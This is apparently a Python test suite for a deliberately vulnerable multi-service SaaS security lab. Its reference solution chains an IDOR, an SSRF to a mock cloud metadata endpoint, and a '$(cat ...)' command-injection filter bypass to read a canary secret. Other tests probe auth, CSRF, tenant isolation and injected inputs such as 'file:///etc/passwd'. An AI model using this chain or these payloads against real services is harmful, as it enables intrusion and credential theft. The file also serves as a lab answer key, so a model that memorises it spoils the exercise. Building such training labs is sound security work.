#!/usr/bin/env python3
"""Tests for the ``saas-hard`` lab services (no Docker).

The three services (``saas.py``, ``admin.py``, ``metadata.py``) run
locally on ephemeral loopback ports against a temporary directory with a
temporary canary.  The centrepiece is the full reference solution for
``docs/saas-lab.md``:

    seeded tenant token (credentials file)
      -> GET /api/v1/invoices?id=3          (IDOR: globex invoice + admin key)
      -> POST /api/v1/export {url: metadata} (SSRF: service token)
      -> POST /maintenance/rotate-logs {"path": "$(cat <canary>)"}
         (service-token auth + $() filter bypass -> canary in tar stderr)

Everything else covers the production-shaped surface around that chain:
auth negatives, tenant isolation on every non-IDOR route, CSRF
rejection, rate limiting, loopback-only metadata, admin filter
behaviour, and malformed-input handling.
"""

from __future__ import annotations

import importlib.util
import json
import os
import re
import secrets
import socket
import sqlite3
import subprocess
import sys
import tempfile
import threading
import unittest
import urllib.error
import urllib.request
from pathlib import Path
from urllib.parse import urlencode

ROOT = Path(__file__).resolve().parent.parent
LAB_DIR = ROOT / "fixtures" / "labs" / "saas-hard"

# The lab modules are loaded by file path (the suite runs with an empty
# PYTHONPATH and the lab directory is not a package).
for _name, _filename in (
    ("_ib_saas_lab_saas", "saas.py"),
    ("_ib_saas_lab_admin", "admin.py"),
    ("_ib_saas_lab_metadata", "metadata.py"),
):
    _spec = importlib.util.spec_from_file_location(_name, LAB_DIR / _filename)
    assert _spec is not None and _spec.loader is not None
    _module = importlib.util.module_from_spec(_spec)
    sys.modules[_name] = _module
    _spec.loader.exec_module(_module)

saas = sys.modules["_ib_saas_lab_saas"]
admin = sys.modules["_ib_saas_lab_admin"]
metadata = sys.modules["_ib_saas_lab_metadata"]

_TENANT_TOKEN_RE = re.compile(r"sk_live_tenant_[A-Za-z0-9_-]+")
_ADMIN_KEY_RE = re.compile(r"sk_live_admin_[A-Za-z0-9_-]+")
_CSRF_RE = re.compile(r'name="csrf_token" value="([^"]+)"')


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


_OPENER = urllib.request.build_opener(
    urllib.request.ProxyHandler({}), _NoRedirect())


def _request(method, url, body=None, headers=None):
    """Return (status, header-list, body-text); redirects are not followed."""

    req = urllib.request.Request(url, data=body, headers=headers or {},
                                 method=method)
    try:
        with _OPENER.open(req, timeout=10) as resp:
            return int(resp.status), list(resp.headers.items()), \
                resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return int(exc.code), list(exc.headers.items()), \
            exc.read().decode("utf-8", "replace")


def _header(headers, name):
    for key, value in headers:
        if key.lower() == name.lower():
            return value
    return ""


def _cookie_value(headers, name):
    for key, value in headers:
        if key.lower() == "set-cookie" and value.startswith(name + "="):
            return value.split(";", 1)[0][len(name) + 1:]
    return ""


class SaaSLabTests(unittest.TestCase):
    """End-to-end tests over the three loopback lab services."""

    @classmethod
    def setUpClass(cls):
        cls._tmp = tempfile.TemporaryDirectory(prefix="saas-lab-test-")
        cls.tmp = Path(cls._tmp.name)
        cls.canary_path = cls.tmp / "vault.key"
        cls.canary_text = "VAULT_KEY=ib_" + secrets.token_urlsafe(24) + "\n"
        cls.canary_path.write_text(cls.canary_text, encoding="utf-8")
        os.chmod(cls.canary_path, 0o600)
        cls.service_token = "diag_" + secrets.token_urlsafe(24)
        cls.root_dir = cls.tmp / "root"
        cls.credentials_path = cls.tmp / "credentials"
        # Generous limits for the shared fixture server; the dedicated
        # rate-limit test builds its own tightly-limited server.
        cls.saas_server = saas.create_server(
            "127.0.0.1", 0, root=str(cls.root_dir),
            credentials_path=str(cls.credentials_path),
            rate_limit_requests=1000, login_rate_limit_requests=1000)
        cls.admin_server = admin.create_server(
            "127.0.0.1", 0, service_token=cls.service_token,
            canary_path=str(cls.canary_path),
            log_path=str(cls.tmp / "admin.log"))
        cls.metadata_server = metadata.create_server(
            "127.0.0.1", 0, service_token=cls.service_token,
            log_path=str(cls.tmp / "metadata.log"))
        cls._threads = []
        for server in (cls.saas_server, cls.admin_server, cls.metadata_server):
            thread = threading.Thread(target=server.serve_forever,
                                      kwargs={"poll_interval": 0.05},
                                      daemon=True)
            thread.start()
            cls._threads.append(thread)
        cls.saas_url = "http://127.0.0.1:{}".format(cls.saas_server.server_address[1])
        cls.admin_url = "http://127.0.0.1:{}".format(cls.admin_server.server_address[1])
        cls.metadata_url = "http://127.0.0.1:{}".format(
            cls.metadata_server.server_address[1])
        cls.db_path = cls.root_dir / "app.db"
        cls._admin_key = None

    @classmethod
    def tearDownClass(cls):
        for server in (cls.saas_server, cls.admin_server, cls.metadata_server):
            server.shutdown()
            server.server_close()
        cls._tmp.cleanup()

    # -- helpers ---------------------------------------------------------------

    def _tenant_token(self):
        text = self.credentials_path.read_text(encoding="utf-8")
        match = _TENANT_TOKEN_RE.search(text)
        self.assertIsNotNone(match, "credentials file must carry a tenant token")
        return match.group(0)

    def _bearer(self, token):
        return {"Authorization": "Bearer " + token}

    def _get_admin_key(self):
        if type(self)._admin_key is None:
            status, _, body = _request(
                "GET", self.saas_url + "/api/v1/invoices?id=3",
                headers=self._bearer(self._tenant_token()))
            self.assertEqual(status, 200, body)
            match = _ADMIN_KEY_RE.search(body)
            self.assertIsNotNone(match, body)
            type(self)._admin_key = match.group(0)
        return type(self)._admin_key

    def _ui_login_raw(self, username, password):
        status, headers, body = _request("GET", self.saas_url + "/login")
        self.assertEqual(status, 200, body)
        csrf_cookie = _cookie_value(headers, "csrf")
        match = _CSRF_RE.search(body)
        self.assertTrue(csrf_cookie and match, body[:400])
        form = urlencode({"username": username, "password": password,
                          "csrf_token": match.group(1)}).encode()
        return _request(
            "POST", self.saas_url + "/login", body=form,
            headers={"Content-Type": "application/x-www-form-urlencoded",
                     "Cookie": "csrf=" + csrf_cookie})

    def _login_session(self, username, password):
        status, headers, body = self._ui_login_raw(username, password)
        self.assertEqual(status, 302, body[:400])
        session = _cookie_value(headers, "session")
        self.assertTrue(session, "login must set a session cookie")
        return session

    def _acme_session(self):
        return self._login_session(saas.DEMO_ACME_USERNAME, saas.DEMO_ACME_PASSWORD)

    def _ui_get(self, path, session=None):
        headers = {"Cookie": "session=" + session} if session else {}
        return _request("GET", self.saas_url + path, headers=headers)

    def _ui_post(self, path, data, session, csrf_token=None):
        form_data = dict(data)
        if csrf_token is not None:
            form_data["csrf_token"] = csrf_token
        return _request(
            "POST", self.saas_url + path,
            body=urlencode(form_data).encode(),
            headers={"Content-Type": "application/x-www-form-urlencoded",
                     "Cookie": "session=" + session})

    @staticmethod
    def _csrf_from(body, occurrence=0):
        matches = _CSRF_RE.findall(body)
        if len(matches) <= occurrence:
            raise AssertionError("csrf token not found in page: %r" % body[:400])
        return matches[occurrence]

    @staticmethod
    def _csrf_for_action(body, action):
        idx = body.find('action="%s"' % action)
        if idx < 0:
            raise AssertionError("form action %r not found" % action)
        match = _CSRF_RE.search(body[idx:idx + 600])
        if match is None:
            raise AssertionError("csrf token for %r not found" % action)
        return match.group(1)

    def _db_rows(self, sql, params=()):
        conn = sqlite3.connect(str(self.db_path))
        conn.row_factory = sqlite3.Row
        try:
            return conn.execute(sql, params).fetchall()
        finally:
            conn.close()

    # -- the reference solution ---------------------------------------------------

    def test_reference_solution_chain(self):
        # 1. Seeded deploy credentials (0644) carry the acme tenant token.
        mode = self.credentials_path.stat().st_mode & 0o777
        self.assertEqual(mode, 0o644)
        creds = self.credentials_path.read_text(encoding="utf-8")
        tenant_token = self._tenant_token()
        self.assertIn("SAAS_BASE_URL=", creds)
        self.assertIn("SAAS_TENANT=acme", creds)

        # The tenant key alone proves caller tenant 2 via the scoped route.
        status, _, body = _request("GET", self.saas_url + "/api/v1/keys",
                                   headers=self._bearer(tenant_token))
        self.assertEqual(status, 200, body)
        keys = json.loads(body)["data"]
        self.assertTrue(keys and all(k["tenant_id"] == 2 for k in keys), body)

        # 2. IDOR: acme token reads globex invoice 3 -> admin API key.
        status, _, body = _request(
            "GET", self.saas_url + "/api/v1/invoices?id=3",
            headers=self._bearer(tenant_token))
        self.assertEqual(status, 200, body)
        invoice = json.loads(body)
        self.assertEqual(invoice["id"], 3)
        self.assertEqual(invoice["tenant_id"], 1)
        admin_key = _ADMIN_KEY_RE.search(body).group(0)
        type(self)._admin_key = admin_key

        # The legacy unversioned alias resolves the same IDOR.
        status, _, body = _request(
            "GET", self.saas_url + "/api/invoices?id=3",
            headers=self._bearer(tenant_token))
        self.assertEqual(status, 200, body)
        self.assertEqual(json.loads(body)["id"], 3)

        # 3. SSRF: admin key + export -> metadata service token.
        metadata_url = (
            self.metadata_url
            + "/latest/meta-data/iam/security-credentials/saas-admin-role")
        status, _, body = _request(
            "POST", self.saas_url + "/api/v1/export",
            body=json.dumps({"url": metadata_url}).encode(),
            headers={**self._bearer(admin_key), "Content-Type": "application/json"})
        self.assertEqual(status, 200, body)
        doc = json.loads(body)
        self.assertEqual(doc["Code"], "Success")
        self.assertEqual(doc["Token"], self.service_token)

        # 4+5. Admin service: $() bypass reads the root canary.
        payload = json.dumps(
            {"path": "$(cat {})".format(self.canary_path)}).encode()
        status, _, body = _request(
            "POST", self.admin_url + "/maintenance/rotate-logs", body=payload,
            headers={"X-Service-Token": doc["Token"],
                     "Content-Type": "application/json"})
        self.assertEqual(status, 200, body)
        result = json.loads(body)
        self.assertIn(self.canary_text.strip(), result["stderr"] + result["stdout"])

    # -- API auth / tenant isolation ----------------------------------------------

    def test_invoices_reject_unauthenticated(self):
        for headers in ({}, {"Authorization": "Bearer not-a-real-token"},
                        {"Authorization": "Token abc"}):
            status, _, body = _request("GET", self.saas_url + "/api/v1/invoices?id=3",
                                       headers=headers)
            self.assertEqual(status, 401, body)
            self.assertEqual(json.loads(body)["error"]["code"], "unauthorized")

    def test_scoped_invoice_path_is_tenant_isolated(self):
        token = self._tenant_token()
        status, _, body = _request("GET", self.saas_url + "/api/v1/invoices/1",
                                   headers=self._bearer(token))
        self.assertEqual(status, 200, body)
        self.assertEqual(json.loads(body)["tenant_id"], 2)
        # Contrast with the IDOR query form: the path form checks ownership.
        status, _, body = _request("GET", self.saas_url + "/api/v1/invoices/3",
                                   headers=self._bearer(token))
        self.assertEqual(status, 404, body)

    def test_invoice_list_scoped_paginated_filtered(self):
        token = self._tenant_token()
        status, _, body = _request(
            "GET", self.saas_url + "/api/v1/invoices?limit=2&offset=0",
            headers=self._bearer(token))
        self.assertEqual(status, 200, body)
        payload = json.loads(body)
        self.assertEqual(len(payload["data"]), 2)
        self.assertGreaterEqual(payload["pagination"]["total"], 3)
        self.assertTrue(all(i["tenant_id"] == 2 for i in payload["data"]))
        self.assertNotIn(self._get_admin_key(), body)
        status, _, body = _request(
            "GET", self.saas_url + "/api/v1/invoices?status=paid",
            headers=self._bearer(token))
        self.assertEqual(status, 200, body)
        data = json.loads(body)["data"]
        self.assertTrue(data and all(i["status"] == "paid" for i in data), body)

    def test_keys_endpoint_own_tenant_only(self):
        status, _, body = _request("GET", self.saas_url + "/api/v1/keys",
                                   headers=self._bearer(self._tenant_token()))
        self.assertEqual(status, 200, body)
        self.assertNotIn(self._get_admin_key(), body)
        for row in json.loads(body)["data"]:
            self.assertEqual(row["tenant_id"], 2)
            self.assertNotIn("token_hash", row)
        status, _, _ = _request("GET", self.saas_url + "/api/v1/keys")
        self.assertEqual(status, 401)

    def test_malformed_api_inputs(self):
        token = self._tenant_token()
        status, _, body = _request("GET", self.saas_url + "/api/v1/invoices?id=abc",
                                   headers=self._bearer(token))
        self.assertEqual(status, 400, body)
        self.assertEqual(json.loads(body)["error"]["code"], "invalid_request")
        status, _, body = _request("GET", self.saas_url + "/api/v1/invoices?id=99999",
                                   headers=self._bearer(token))
        self.assertEqual(status, 404, body)
        status, headers, body = _request("DELETE", self.saas_url + "/api/v1/invoices",
                                         headers=self._bearer(token))
        self.assertEqual(status, 405, body)
        self.assertEqual(json.loads(body)["error"]["code"], "method_not_allowed")
        status, _, body = _request("GET", self.saas_url + "/api/v1/invoices?limit=nope",
                                   headers=self._bearer(token))
        self.assertEqual(status, 400, body)
        status, _, body = _request("GET", self.saas_url + "/api/v1/nope",
                                   headers=self._bearer(token))
        self.assertEqual(status, 404, body)

    # -- export (SSRF surface) -------------------------------------------------------

    def test_export_requires_admin_key(self):
        url = self.metadata_url + "/latest/meta-data/iam/security-credentials/"
        status, _, body = _request(
            "POST", self.saas_url + "/api/v1/export",
            body=json.dumps({"url": url}).encode(),
            headers={**self._bearer(self._tenant_token()),
                     "Content-Type": "application/json"})
        self.assertEqual(status, 403, body)
        status, _, body = _request(
            "POST", self.saas_url + "/api/v1/export",
            body=json.dumps({"url": url}).encode(),
            headers={"Content-Type": "application/json"})
        self.assertEqual(status, 401, body)

    def test_export_blocks_link_local_metadata_ip(self):
        # The decoy check blocks before any fetch happens.
        status, _, body = _request(
            "POST", self.saas_url + "/api/v1/export",
            body=json.dumps({"url": "http://169.254.169.254/latest/meta-data/"}).encode(),
            headers={**self._bearer(self._get_admin_key()),
                     "Content-Type": "application/json"})
        self.assertEqual(status, 403, body)
        self.assertEqual(json.loads(body)["error"]["code"], "blocked_destination")

    def test_export_malformed_inputs(self):
        admin_key = self._get_admin_key()
        headers = {**self._bearer(admin_key), "Content-Type": "application/json"}
        status, _, body = _request("POST", self.saas_url + "/api/v1/export",
                                   body=b"not json", headers=headers)
        self.assertEqual(status, 400, body)
        status, _, body = _request("POST", self.saas_url + "/api/v1/export",
                                   body=json.dumps({}).encode(), headers=headers)
        self.assertEqual(status, 400, body)
        status, _, body = _request(
            "POST", self.saas_url + "/api/v1/export",
            body=json.dumps({"url": "file:///etc/passwd"}).encode(), headers=headers)
        self.assertEqual(status, 400, body)

    # -- UI auth, CSRF, sessions -------------------------------------------------------

    def test_dashboard_requires_session_and_is_scoped(self):
        status, headers, _ = self._ui_get("/dashboard")
        self.assertEqual(status, 302)
        self.assertEqual(_header(headers, "Location"), "/login")
        session = self._acme_session()
        status, _, body = self._ui_get("/dashboard", session)
        self.assertEqual(status, 200, body)
        self.assertIn("acme", body)
        self.assertNotIn(self._get_admin_key(), body)

    def test_ui_invoice_pages_are_tenant_scoped(self):
        session = self._acme_session()
        status, _, body = self._ui_get("/invoices", session)
        self.assertEqual(status, 200, body)
        self.assertIn("ACME monthly platform plan", body)
        self.assertNotIn(self._get_admin_key(), body)
        status, _, body = self._ui_get("/invoices/1", session)
        self.assertEqual(status, 200, body)
        self.assertIn("Platform subscription", body)
        # Invoice 3 (globex) is off-limits in the UI even though the API
        # IDOR above exposes it.
        status, _, _ = self._ui_get("/invoices/3", session)
        self.assertEqual(status, 404)

    def test_login_wrong_password_and_csrf_rejection(self):
        status, _, body = self._ui_login_raw(saas.DEMO_ACME_USERNAME, "wrong-password")
        self.assertEqual(status, 401, body)
        # Correct credentials without any CSRF cookie/token are refused.
        form = urlencode({"username": saas.DEMO_ACME_USERNAME,
                          "password": saas.DEMO_ACME_PASSWORD}).encode()
        status, _, body = _request(
            "POST", self.saas_url + "/login", body=form,
            headers={"Content-Type": "application/x-www-form-urlencoded"})
        self.assertEqual(status, 403, body)

    def test_logout_revokes_session(self):
        session = self._acme_session()
        status, _, body = self._ui_get("/dashboard", session)
        self.assertEqual(status, 200, body)
        match = re.search(r'action="/logout">(.{0,200})', body)
        self.assertIsNotNone(match, body[:400])
        csrf_match = _CSRF_RE.search(match.group(1))
        self.assertIsNotNone(csrf_match)
        status, _, _ = self._ui_post("/logout", {}, session,
                                     csrf_token=csrf_match.group(1))
        self.assertEqual(status, 302)
        status, headers, _ = self._ui_get("/dashboard", session)
        self.assertEqual(status, 302)
        self.assertEqual(_header(headers, "Location"), "/login")

    def test_register_creates_workspace_and_session(self):
        suffix = secrets.token_hex(4)
        status, headers, body = _request("GET", self.saas_url + "/register")
        self.assertEqual(status, 200, body)
        csrf_cookie = _cookie_value(headers, "csrf")
        status, headers, body = _request(
            "POST", self.saas_url + "/register",
            body=urlencode({
                "tenant": "regws-" + suffix,
                "username": "owner@regws-%s.example" % suffix,
                "password": "RegPassword!99",
                "csrf_token": self._csrf_from(body)}).encode(),
            headers={"Content-Type": "application/x-www-form-urlencoded",
                     "Cookie": "csrf=" + csrf_cookie})
        self.assertEqual(status, 302, body[:400])
        session = _cookie_value(headers, "session")
        self.assertTrue(session)
        status, _, body = self._ui_get("/dashboard", session)
        self.assertEqual(status, 200, body)
        self.assertIn("regws-" + suffix, body)

    def test_password_reset_flow(self):
        username = "billing@acme.example"
        new_password = "ResetPassword!42"
        status, headers, body = _request("GET", self.saas_url + "/forgot-password")
        self.assertEqual(status, 200, body)
        csrf_cookie = _cookie_value(headers, "csrf")
        status, _, body = _request(
            "POST", self.saas_url + "/forgot-password",
            body=urlencode({"username": username,
                            "csrf_token": self._csrf_from(body)}).encode(),
            headers={"Content-Type": "application/x-www-form-urlencoded",
                     "Cookie": "csrf=" + csrf_cookie})
        self.assertEqual(status, 200, body)
        match = re.search(r"/reset-password\?token=([A-Za-z0-9_-]+)", body)
        self.assertIsNotNone(match, body[:600])
        token = match.group(1)
        # The reset form carries its own CSRF token + hidden reset token.
        status, headers, body = _request(
            "GET", self.saas_url + "/reset-password?token=" + token,
            headers={"Cookie": "csrf=" + csrf_cookie})
        self.assertEqual(status, 200, body)
        status, _, body = _request(
            "POST", self.saas_url + "/reset-password",
            body=urlencode({"token": token, "password": new_password,
                            "confirm": new_password,
                            "csrf_token": self._csrf_from(body)}).encode(),
            headers={"Content-Type": "application/x-www-form-urlencoded",
                     "Cookie": "csrf=" + (_cookie_value(headers, "csrf") or csrf_cookie)})
        self.assertEqual(status, 302, body[:400])
        # New password works; the old one no longer does.
        session = self._login_session(username, new_password)
        self.assertTrue(session)
        status, _, _ = self._ui_login_raw(username, "AcmeBilling!2024")
        self.assertEqual(status, 401)

    def test_tenant_settings_owner_rename(self):
        suffix = secrets.token_hex(4)
        status, headers, body = _request("GET", self.saas_url + "/register")
        csrf_cookie = _cookie_value(headers, "csrf")
        status, headers, body = _request(
            "POST", self.saas_url + "/register",
            body=urlencode({
                "tenant": "setws-" + suffix,
                "username": "owner@setws-%s.example" % suffix,
                "password": "SetPassword!99",
                "csrf_token": self._csrf_from(body)}).encode(),
            headers={"Content-Type": "application/x-www-form-urlencoded",
                     "Cookie": "csrf=" + csrf_cookie})
        self.assertEqual(status, 302, body[:400])
        session = _cookie_value(headers, "session")
        status, _, body = self._ui_get("/settings", session)
        self.assertEqual(status, 200, body)
        status, _, body = self._ui_post(
            "/settings", {"tenant_name": "renamed-" + suffix}, session,
            csrf_token=self._csrf_for_action(body, "/settings"))
        self.assertEqual(status, 302, body[:400])
        status, _, body = self._ui_get("/settings", session)
        self.assertEqual(status, 200, body)
        self.assertIn("renamed-" + suffix, body)

    def test_api_keys_ui_create_use_revoke(self):
        session = self._acme_session()
        status, _, body = self._ui_get("/keys", session)
        self.assertEqual(status, 200, body)
        name = "test-key-" + secrets.token_hex(3)
        status, _, body = self._ui_post("/keys", {"name": name}, session,
                                        csrf_token=self._csrf_for_action(body, "/keys"))
        self.assertEqual(status, 200, body)
        match = _TENANT_TOKEN_RE.search(body)
        self.assertIsNotNone(match, body[:600])
        new_token = match.group(0)
        status, _, body = _request("GET", self.saas_url + "/api/v1/keys",
                                   headers=self._bearer(new_token))
        self.assertEqual(status, 200, body)
        row = self._db_rows("SELECT id FROM api_keys WHERE name = ?", (name,))[0]
        status, _, body = self._ui_get("/keys", session)
        status, _, _ = self._ui_post(
            "/keys/%d/revoke" % row["id"], {}, session,
            csrf_token=self._csrf_for_action(body, "/keys/%d/revoke" % row["id"]))
        self.assertEqual(status, 302)
        status, _, _ = _request("GET", self.saas_url + "/api/v1/keys",
                                headers=self._bearer(new_token))
        self.assertEqual(status, 401)

    def test_tickets_create_reply_and_isolation(self):
        session = self._acme_session()
        subject = "Blank export " + secrets.token_hex(3)
        status, _, body = self._ui_get("/tickets/new", session)
        self.assertEqual(status, 200, body)
        # CSRF rejection on ticket creation.
        status, _, _ = self._ui_post(
            "/tickets/new", {"subject": subject, "body": "hello"}, session)
        self.assertEqual(status, 403)
        status, headers, body = self._ui_post(
            "/tickets/new",
            {"subject": subject, "body": "The export is blank.", "priority": "high"},
            session, csrf_token=self._csrf_for_action(body, "/tickets/new"))
        self.assertEqual(status, 302, body[:400])
        location = _header(headers, "Location")
        self.assertTrue(location.startswith("/tickets/"), location)
        status, _, body = self._ui_get(location, session)
        self.assertEqual(status, 200, body)
        self.assertIn(subject, body)
        status, _, body = self._ui_post(
            location, {"body": "Following up with details."}, session,
            csrf_token=self._csrf_for_action(body, location))
        self.assertEqual(status, 302, body[:400])
        status, _, body = self._ui_get(location, session)
        self.assertIn("Following up with details.", body)
        # Another tenant's ticket is invisible (404), not just hidden.
        other = self._db_rows(
            "SELECT id FROM tickets WHERE tenant_id != 2 ORDER BY id LIMIT 1")[0]
        status, _, _ = self._ui_get("/tickets/%d" % other["id"], session)
        self.assertEqual(status, 404)

    def test_staff_console_role_gated_and_no_admin_key(self):
        staff = self._login_session(saas.STAFF_USERNAME, saas.STAFF_PASSWORD)
        status, _, body = self._ui_get("/staff", staff)
        self.assertEqual(status, 200, body)
        self.assertIn("globex", body)
        self.assertIn("acme", body)
        self.assertIn(saas.DEMO_ACME_USERNAME, body)
        # The console must not shortcut to the admin key / invoice notes.
        self.assertNotIn(self._get_admin_key(), body)
        acme = self._acme_session()
        status, _, _ = self._ui_get("/staff", acme)
        self.assertEqual(status, 403)

    # -- HTTP hygiene --------------------------------------------------------------------

    def test_health_ready_static_and_security_headers(self):
        for url in (self.saas_url, self.admin_url, self.metadata_url):
            status, _, body = _request("GET", url + "/health")
            self.assertEqual(status, 200, body)
            status, _, _ = _request("GET", url + "/ready")
            self.assertEqual(status, 200)
        status, headers, body = _request(
            "GET", self.saas_url + "/ready",
            headers={"X-Request-Id": "test-rid-123"})
        self.assertEqual(status, 200, body)
        self.assertEqual(json.loads(body)["schema_version"], 1)
        self.assertEqual(_header(headers, "X-Request-Id"), "test-rid-123")
        status, headers, body = _request("GET", self.saas_url + "/api/docs")
        self.assertEqual(status, 200, body)
        self.assertIn("default-src 'self'", _header(headers, "Content-Security-Policy"))
        self.assertEqual(_header(headers, "X-Content-Type-Options"), "nosniff")
        self.assertEqual(_header(headers, "X-Frame-Options"), "DENY")
        self.assertTrue(_header(headers, "X-Request-Id"))
        status, headers, body = _request("GET", self.saas_url + "/static/app.css")
        self.assertEqual(status, 200, body)
        self.assertIn("text/css", _header(headers, "Content-Type"))
        self.assertIn(".card", body)
        status, headers, _ = _request("GET", self.saas_url + "/static/app.js")
        self.assertEqual(status, 200)
        self.assertIn("javascript", _header(headers, "Content-Type"))

    def test_openapi_and_docs(self):
        status, _, body = _request("GET", self.saas_url + "/api/openapi.json")
        self.assertEqual(status, 200, body)
        spec = json.loads(body)
        self.assertEqual(spec["openapi"], "3.0.3")
        for path in ("/api/v1/invoices", "/api/v1/export", "/api/v1/keys"):
            self.assertIn(path, spec["paths"])
        status, _, body = _request("GET", self.saas_url + "/api/docs")
        self.assertEqual(status, 200, body)
        self.assertIn("127.0.0.1:9000/maintenance/rotate-logs", body)
        self.assertIn("127.0.0.1:9001/latest/meta-data", body)
        self.assertIn("169.254.169.254", body)

    def test_rate_limit_returns_429(self):
        rl_root = self.tmp / "ratelimit-root"
        server = saas.create_server(
            "127.0.0.1", 0, root=str(rl_root),
            credentials_path=str(self.tmp / "ratelimit-credentials"),
            rate_limit_requests=3, rate_limit_window_seconds=60,
            login_rate_limit_requests=1000)
        thread = threading.Thread(target=server.serve_forever,
                                  kwargs={"poll_interval": 0.05}, daemon=True)
        thread.start()
        try:
            url = "http://127.0.0.1:{}/api/v1/invoices?id=1".format(
                server.server_address[1])
            statuses = [_request("GET", url)[0] for _ in range(3)]
            self.assertEqual(statuses, [401, 401, 401])
            status, headers, body = _request("GET", url)
            self.assertEqual(status, 429, body)
            self.assertEqual(json.loads(body)["error"]["code"], "rate_limited")
            self.assertEqual(_header(headers, "Retry-After"), "60")
        finally:
            server.shutdown()
            server.server_close()

    def test_audit_log_records_chain_actions(self):
        # Fresh IDOR + export so the audit assertions are self-contained.
        admin_key = self._get_admin_key()
        status, _, body = _request(
            "POST", self.saas_url + "/api/v1/export",
            body=json.dumps({"url": self.metadata_url
                             + "/latest/meta-data/iam/security-credentials/saas-admin-role"}).encode(),
            headers={**self._bearer(admin_key), "Content-Type": "application/json"})
        self.assertEqual(status, 200, body)
        session = self._acme_session()  # also records an auth.login row
        self.assertTrue(session)
        rows = self._db_rows(
            "SELECT action, resource, actor FROM audit_log")
        actions = {r["action"] for r in rows}
        self.assertIn("invoice.read_by_id", actions)
        self.assertIn("export.run", actions)
        self.assertIn("auth.login", actions)
        blob = " ".join("%s %s %s" % (r["action"], r["resource"], r["actor"])
                        for r in rows)
        self.assertNotIn(self._tenant_token(), blob)
        self.assertNotIn(self._get_admin_key(), blob)
        self.assertNotIn(self.canary_text.strip(), blob)

    def test_seed_cli_writes_credentials(self):
        db_path = self.tmp / "seedcli" / "app.db"
        creds_path = self.tmp / "seedcli" / "credentials"
        completed = subprocess.run(
            [sys.executable, str(LAB_DIR / "seed.py"),
             "--db", str(db_path), "--credentials", str(creds_path),
             "--base-url", "http://127.0.0.1:3000"],
            capture_output=True, text=True, timeout=60,
            env={**os.environ, "PYTHONPATH": ""})
        self.assertEqual(completed.returncode, 0, completed.stderr)
        self.assertNotIn("sk_live_", completed.stdout + completed.stderr)
        self.assertEqual(creds_path.stat().st_mode & 0o777, 0o644)
        token = _TENANT_TOKEN_RE.search(
            creds_path.read_text(encoding="utf-8")).group(0)
        server = saas.create_server(
            "127.0.0.1", 0, db_path=str(db_path),
            log_path=str(self.tmp / "seedcli" / "app.log"),
            credentials_path=str(self.tmp / "seedcli" / "other-credentials"))
        thread = threading.Thread(target=server.serve_forever,
                                  kwargs={"poll_interval": 0.05}, daemon=True)
        thread.start()
        try:
            status, _, body = _request(
                "GET", "http://127.0.0.1:{}/api/v1/keys".format(
                    server.server_address[1]),
                headers=self._bearer(token))
            self.assertEqual(status, 200, body)
        finally:
            server.shutdown()
            server.server_close()

    # -- metadata service ------------------------------------------------------------------

    def test_metadata_role_and_token_documents(self):
        status, headers, body = _request(
            "GET", self.metadata_url + "/latest/meta-data/iam/security-credentials/")
        self.assertEqual(status, 200, body)
        self.assertEqual(body.strip(), "saas-admin-role")
        status, _, body = _request(
            "GET", self.metadata_url
            + "/latest/meta-data/iam/security-credentials/saas-admin-role")
        self.assertEqual(status, 200, body)
        doc = json.loads(body)
        self.assertEqual(doc["Code"], "Success")
        self.assertEqual(doc["Token"], self.service_token)
        self.assertTrue(doc["Expiration"].endswith("Z"))
        status, _, _ = _request(
            "GET", self.metadata_url
            + "/latest/meta-data/iam/security-credentials/other-role")
        self.assertEqual(status, 404)

    def test_services_bound_to_loopback_only(self):
        for server in (self.saas_server, self.admin_server, self.metadata_server):
            self.assertEqual(server.server_address[0], "127.0.0.1")
        # Connecting via a non-loopback local address must fail.
        try:
            host_ip = socket.gethostbyname(socket.gethostname())
        except OSError:
            host_ip = "127.0.0.1"
        if host_ip == "127.0.0.1":
            self.skipTest("no non-loopback local address available")
        port = self.metadata_server.server_address[1]
        with self.assertRaises(OSError):
            with socket.create_connection((host_ip, port), timeout=2):
                pass

    # -- admin service -----------------------------------------------------------------------

    def test_admin_rejects_missing_and_wrong_token(self):
        payload = json.dumps({"path": "/var/log/saas"}).encode()
        url = self.admin_url + "/maintenance/rotate-logs"
        status, _, body = _request("POST", url, body=payload,
                                   headers={"Content-Type": "application/json"})
        self.assertEqual(status, 401, body)
        status, _, body = _request(
            "POST", url, body=payload,
            headers={"X-Service-Token": "diag_wrong-token",
                     "Content-Type": "application/json"})
        self.assertEqual(status, 401, body)
        self.assertEqual(json.loads(body)["error"]["code"], "unauthorized")

    def test_admin_filter_blocks_separators_but_not_substitution(self):
        headers = {"X-Service-Token": self.service_token,
                   "Content-Type": "application/json"}
        url = self.admin_url + "/maintenance/rotate-logs"
        for char in ";|&`><":
            status, _, body = _request(
                "POST", url,
                body=json.dumps({"path": "/tmp/x" + char + "id"}).encode(),
                headers=headers)
            self.assertEqual(status, 400, "char %r: %s" % (char, body))
            self.assertNotIn("uid=", body)
        self.assertTrue(admin.is_filter_blocked("/tmp;a"))
        self.assertFalse(admin.is_filter_blocked("$(cat /root/.ops/vault.key)"))
        self.assertFalse(admin.is_filter_blocked("/tmp/x\nid"))

    def test_admin_malformed_inputs_and_legit_path(self):
        headers = {"X-Service-Token": self.service_token,
                   "Content-Type": "application/json"}
        url = self.admin_url + "/maintenance/rotate-logs"
        status, _, body = _request("POST", url, body=b"{not json", headers=headers)
        self.assertEqual(status, 400, body)
        status, _, body = _request("POST", url, body=json.dumps({}).encode(),
                                   headers=headers)
        self.assertEqual(status, 400, body)
        status, _, body = _request("POST", url,
                                   body=json.dumps({"path": 42}).encode(),
                                   headers=headers)
        self.assertEqual(status, 400, body)
        status, _, body = _request(
            "POST", url, body=json.dumps({"path": str(self.tmp)}).encode(),
            headers=headers)
        self.assertEqual(status, 200, body)
        result = json.loads(body)
        self.assertEqual(result["returncode"], 0)
        self.assertIn("stdout", result)
        self.assertIn("stderr", result)

    def test_admin_rotate_logs_bypass_reads_canary(self):
        # Direct (non-SSRF) check of the documented $() bypass payload.
        status, _, body = _request(
            "POST", self.admin_url + "/maintenance/rotate-logs",
            body=json.dumps(
                {"path": "$(cat {})".format(self.canary_path)}).encode(),
            headers={"X-Service-Token": self.service_token,
                     "Content-Type": "application/json"})
        self.assertEqual(status, 200, body)
        self.assertIn(self.canary_text.strip(), body)

    def test_admin_health_needs_no_auth(self):
        status, _, body = _request("GET", self.admin_url + "/health")
        self.assertEqual(status, 200, body)
